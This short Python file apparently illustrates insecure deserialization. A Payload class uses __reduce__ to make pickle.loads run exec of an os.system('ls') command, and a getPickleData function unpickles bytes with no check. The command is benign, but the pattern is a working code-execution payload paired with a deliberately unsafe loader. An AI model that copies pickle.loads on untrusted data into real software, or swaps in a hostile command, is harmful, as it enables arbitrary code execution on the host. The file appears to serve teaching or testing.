import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def getPickleData(pickled_data: bytes):
    '''
    Get the unserialized data from the pickled data and return it
    '''
    return pickle.loads(pickled_data)


def main():
    payload = Payload()
    pickled_data = makePickleData(payload)
    unpickled_data = getPickleData(pickled_data)
    print(unpickled_data)


if __name__ == '__main__':
    main()